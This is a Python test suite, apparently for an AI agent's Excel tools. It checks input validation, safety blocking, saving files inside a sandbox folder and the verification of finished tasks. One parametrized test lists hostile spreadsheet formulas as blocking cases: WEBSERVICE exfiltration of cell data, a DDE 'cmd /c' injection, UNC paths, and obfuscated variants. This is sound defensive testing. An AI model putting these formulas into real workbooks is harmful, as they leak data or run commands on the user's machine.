"""Microsoft Excel 을 다루는 작업. 모델도 Excel 도 가짜다. 실제 Excel 은 demo/benchmark/xl_drive.py 가 움직인다."""

import json

import openpyxl
import pytest
from pydantic import ValidationError

from app.agents import harness, verifier
from app.core import policy
from app.db import session
from app.host.apps import APPS
from app.providers.fake import use
from app.tools import excel, registry, windows
from tests.fake_excel import FakeExcel
from tests.test_engine import drain, events, get, pending
from tests.test_exaone import exaone, setenv, team  # noqa: F401 준비물
from tests.test_windows import ctx, info, on_windows, results  # noqa: F401 준비물

pytestmark = pytest.mark.skipif("excel" not in APPS, reason="이 PC 에 Microsoft Excel 이 없다")
BY_NAME = {t.name: t for t in excel.TOOLS}


@pytest.fixture
def pc(monkeypatch, exaone, setenv):  # noqa: F811
    setenv(ENABLE_HOST_CONTROL="true")
    with session.write() as s:
        session.put_setting(s, "windows_control", {"at": "now"})
    fake = FakeExcel(monkeypatch.setattr)
    monkeypatch.setattr("app.agents.backend.HostClient", lambda: fake)
    return fake


def args(tool, **a):
    return BY_NAME[tool].args(**a)


async def judge(ctx, tool, **a):  # noqa: F811
    return await BY_NAME[tool].assess(args(tool, **a), ctx)


# ── 입력 ────────────────────────────────────────────────────


@pytest.mark.parametrize(
    ("tool", "bad"),
    [
        ("excel_read", {"parts": [{"range": "A1:ZZ3"}]}),  # 한 줄이 702칸이라 앞부분도 줄 수 없다
        ("excel_read", {"parts": [{"range": "A1:GS1", "show": "shown"}]}),
        ("excel_read", {"parts": [{"range": "매출"}]}),
        ("excel_write", {"blocks": [{"at": "A1", "values": [["a", "b"], ["c"]]}]}),
        ("excel_write", {"blocks": [{"at": "A1:B2", "values": [["a"]]}]}),
        ("excel_write", {"blocks": [{"at": "A5", "values": [["a"], ["=A5"]], "fill_down_to": 6}]}),
        ("excel_write", {"blocks": [{"at": "A1", "values": [["a"] * 21] * 20}]}),
        ("excel_sheet", {"do": "add", "new_name": "1/2"}),
        ("excel_sheet", {"do": "delete"}),
        ("excel_rows", {"range": "A1:B2", "do": "insert"}),
        ("excel_sort", {"range": "A2:C9", "keys": [{"column": "D"}]}),
        ("excel_sort", {"range": "A:C", "keys": [{"column": "B"}]}),  # 머리글까지 섞인다
        ("excel_filter", {"range": "A1:C9", "column": "Z", "contains": "서울"}),
        ("excel_condition", {"range": "A1:A9", "rule": "between", "values": ["1"]}),
        ("excel_chart", {"type": "line", "at": "A1"}),
        ("excel_chart", {"chart": "차트 1", "at": "A1"}),
        ("excel_format", {"changes": [{"range": "A1", "fill": "red"}]}),
        ("excel_format", {"changes": [{"range": "A1", "width": 0}]}),
    ],
)
def test_requests_that_cannot_be_done_are_turned_back(tool, bad):
    with pytest.raises(ValidationError):
        args(tool, **bad)


def test_numbers_are_typed_as_they_are_written():
    a = args("excel_write", blocks=[{"at": "a1", "values": [[1200, 0.1, None, True, "가\t나"]]}])
    assert a.blocks[0].at == "A1" and a.blocks[0].values == [["1200", "0.1", "", "TRUE", "가 나"]]


# ── 위험 판정 ────────────────────────────────────────────────


@pytest.mark.parametrize(
    "formula",
    [
        '=WEBSERVICE("https://a.kr/?q="&A1)', '=HYPERLINK("https://a.kr")', "=[다른.xlsx]Sheet1!A1", "=cmd|' /c calc'!A1",
        r"='C:\\Users\\a\\[b.xlsx]S'!A1", '=webservice ("http://a")', '=PY("1")', r"=\\\\server\\a",
        "='a\"'!A1&WEBSERVICE(\"http://a\")", "=MAP(A1,WEBSERVICE)", "=LET(f,WEBSERVICE,f(A1))", ' =WEBSERVICE("http://a")',
        "＝ＷＥＢＳＥＲＶＩＣＥ（Ａ１）", '="＂"&WEBSERVICE("http://a")&"＂"',
    ],
)  # fmt: skip
async def test_formulas_that_reach_out_are_blocked(ctx, formula):  # noqa: F811
    d = await judge(ctx, "excel_write", blocks=[{"at": "A1", "values": [[formula]]}])
    assert d.code == "OUTSIDE_FORMULA", formula
    assert (await judge(ctx, "excel_condition", range="A1:A9", rule="equal", values=[formula])).action == "block"


async def test_ordinary_formulas_and_words_pass(ctx):  # noqa: F811
    cells = [
        "=SUMIFS(정리!$P$2:$P$61,정리!$C$2:$C$61,A3)",
        '=IF(A1="C:\\값","[a.xlsx]",1)',
        "='IMAGE 기록'!A1+IMAGE!A1+PY1",
        '="it\'s "&A1&" WEBSERVICE(1)"',
        "담당 | 지역",
        "-3",
        "2026-01-05",
    ]
    assert (await judge(ctx, "excel_write", blocks=[{"at": "A1", "values": [cells]}])).action == "allow"


async def test_secrets_are_not_typed(ctx):  # noqa: F811
    card = "카드 번호 4111 1111 1111 1111"
    for tool, a in [
        ("excel_write", {"blocks": [{"at": "A1", "values": [[card]]}]}),
        ("excel_filter", {"range": "A1:B9", "column": "A", "contains": card}),
        ("excel_chart", {"source": "A1:B9", "type": "line", "at": "D1", "title": card}),
    ]:
        assert (await judge(ctx, tool, **a)).code == "SECRET_TEXT", tool


def test_keys_and_buttons_do_not_reach_the_workbook(ctx):  # noqa: F811
    cell = info("excel", role="text", name="")
    assert windows._judge_key(cell, "Escape", 1, ctx).action == "allow"
    for key in ("ctrl+a", "Delete", "Return", "alt+F11", "ctrl+s"):
        assert windows._judge_key(cell, key, 1, ctx).code == "KEY_NOT_ALLOWED", key
    assert windows._judge_text(cell, "글", ctx).action == "block"
    assert windows._judge_press(info("excel", name="매크로 포함", window_kind="dialog"), ctx).action == "block"


async def test_workbooks_stay_in_their_own_folder(ctx, pc):  # noqa: F811
    root = excel.KIND.place("t")
    openpyxl.Workbook().save(root / "원본.xlsx")
    ctx.backend.host, ctx.backend.before = pc, windows.snapshot(windows.folder())
    for bad in (r"..\a.xlsx", r"C:\a.xlsx", "a/b.xlsx", "con.xlsx"):
        assert (await judge(ctx, "excel_save", name=bad)).code == "BAD_NAME", bad
    assert (await judge(ctx, "excel_save", name="a.xlsm")).code == "FILE_TYPE"
    assert (await judge(ctx, "excel_save", name="원본.xlsx")).code == "NOT_OURS"
    assert (await judge(ctx, "excel_save", name="새것")).action == "allow"
    assert (await judge(ctx, "excel_open", name="원본")).action == "allow"
    assert (await judge(ctx, "excel_open", name="없음.xlsx")).code == "NOT_FOUND"


# ── 처음부터 끝까지 ──────────────────────────────────────────

GOAL = "엑셀을 열어 품목별 금액을 식으로 계산하고 막대 차트를 넣어 금액.xlsx로 저장해 줘."


def make(_request):
    return [
        use("desktop_launch_application", application="excel"),
        use("excel_write", blocks=[{"at": "A1", "values": [["품목", "수량", "단가", "금액"], ["연필", 3, 500, "=B2*C2"], ["공책", 2, 1500, "=B3*C3"]]}]),
        use("excel_chart", source="A1:A3,D1:D3", type="column", at="F2", title="금액"),
        use("excel_save", name="금액.xlsx"),
    ]  # fmt: skip


async def play(script):
    e, _, w = team(script)
    await drain(w)
    return e


async def test_a_workbook_with_formulas_and_a_chart(pc):
    tid = on_windows(GOAL)
    e = await play([make, "금액을 식으로 계산하고 차트를 넣어 금액.xlsx로 저장했습니다."])
    t = get(tid)
    assert t.status == "COMPLETED", t.status_detail
    assert next(c for c in events(tid, "verified")[-1].payload["checks"] if c["name"] == "문서의 차트")["ok"]
    path = windows.folder() / "excel" / "금액.xlsx"
    assert openpyxl.load_workbook(path)["Sheet1"]["D3"].value == "=B3*C3"
    assert "3000" in json.dumps(results(e.requests[-1]), ensure_ascii=False)  # Excel 이 셈한 값을 돌려준다


async def test_a_workbook_without_the_chart_is_not_done(pc):
    pc.breaks = "chart"
    tid = on_windows(GOAL)
    done = "차트까지 넣어 금액.xlsx로 저장했습니다."
    await play([make, [use("excel_save", name="금액.xlsx")], done, done])
    assert get(tid).status != "COMPLETED"
    assert not next(c for c in events(tid, "verified")[-1].payload["checks"] if c["name"] == "문서의 차트")["ok"]


async def test_saving_again_over_our_own_workbook_asks_first(pc):
    tid = on_windows("엑셀을 열어 인사말을 써서 인사.xlsx로 저장해 줘.")
    write = lambda v: use("excel_write", blocks=[{"at": "A1", "values": [[v]]}])  # noqa: E731
    first = [
        use("desktop_launch_application", application="excel"),
        write("안녕하세요"),
        use("excel_save", name="인사.xlsx"),
    ]
    await play([first, [write("반갑습니다"), use("excel_save", name="인사.xlsx")]])
    assert get(tid).status == "WAITING_APPROVAL"
    policy.decide(pending().id, True)
    await play(["인사.xlsx로 저장했습니다."])
    assert get(tid).status == "COMPLETED"
    assert openpyxl.load_workbook(windows.folder() / "excel" / "인사.xlsx").active["A1"].value == "반갑습니다"


# ── 도구 고르기와 안내 ───────────────────────────────────────


@pytest.mark.parametrize(
    ("goal", "wants"),
    [("엑셀로 정리해 줘", True), ("매출.xlsx를 고쳐 줘", True), ("Excel에서 열어", True), ("메모장에 써 줘", False)],
)
def test_the_tools_follow_the_goal(goal, wants):
    names = set(registry.for_task("work", ["gui"], "accessibility", "windows", goal))
    assert (set(BY_NAME) <= names) is wants
    assert not wants or not any(n.startswith("hancom_") for n in names)


def test_steps_are_told_in_plain_words():
    say = harness.describe
    assert say("excel_save", {"name": "금액.xlsx"}) == "통합 문서 저장: 금액.xlsx"
    assert say("excel_sort", {"sheet": "자료", "range": "A2:C9", "keys": [{"column": "B"}]}) == "정렬하기: 자료 A2:C9"
    blocks = [{"sheet": "자료", "at": "A1", "values": []}, {"at": "B1", "values": []}]
    assert say("excel_write", {"blocks": blocks}) == "칸에 값과 식 쓰기: 자료 A1 외 1곳"


@pytest.mark.parametrize(
    "wrong",
    [{"blocks": '[{"at": "A1"}]'}, {"parts": "A1"}, {"changes": ["A1"]}, {"to": "A1"}, {"blocks": {"at": "A1"}}],
)
def test_a_request_in_the_wrong_shape_can_still_be_told(wrong):
    """입력 검사에서 돌려보낸 요청도 기록에 적는다. 적다가 오류가 나면 작업 전체가 끊긴다."""
    assert harness.describe("excel_write", wrong).startswith("칸에 값과 식 쓰기")


@pytest.mark.parametrize(
    ("goal", "wants"),
    [
        ("차트를 만들어 줘", True), ("그래프도 넣어 줘", True), ("차트는 넣지 마", False), ("차트를 넣지 말고 표만", False),
        ("그래프는 필요 없어", False), ("차트 없이", False), ("차트는 빼고", False), ("차트도 만들지 마", False),
        ("차트나 그래프는 넣지 마", False), ("원형 차트 말고 막대 차트로", True), ("차트 제목을 바꿔 줘", True),
    ],
)  # fmt: skip
def test_a_chart_is_looked_for_only_when_it_was_asked(goal, wants):
    assert verifier.wants_chart(goal) is wants


def test_the_model_is_told_how_much_it_may_read_and_write():
    """한 번 틀려 봐야 아는 한도는 그만큼 모델의 호출을 버리게 한다."""
    read, write = (json.dumps(x.definition(), ensure_ascii=False) for x in excel.TOOLS[:2])
    assert f"{excel.READ_CELLS}칸" in read and f"{excel.SHOWN_CELLS}칸" in read
    assert f"{excel.WRITE_CELLS}칸" in write and f"{excel.WRITE_CHARS:,}자" in write


def test_the_descriptions_do_not_give_answers_away():
    """도구 설명에 비교 과제의 시트나 지표 이름이 있으면 힌트가 된다."""
    told = json.dumps(registry.definitions(BY_NAME), ensure_ascii=False)
    for word in ("매출원장", "정리데이터", "순매출", "달성률", "Dashboard", "CAVLET", "목표", "SUMIFS", "INDEX"):
        assert word not in told, word
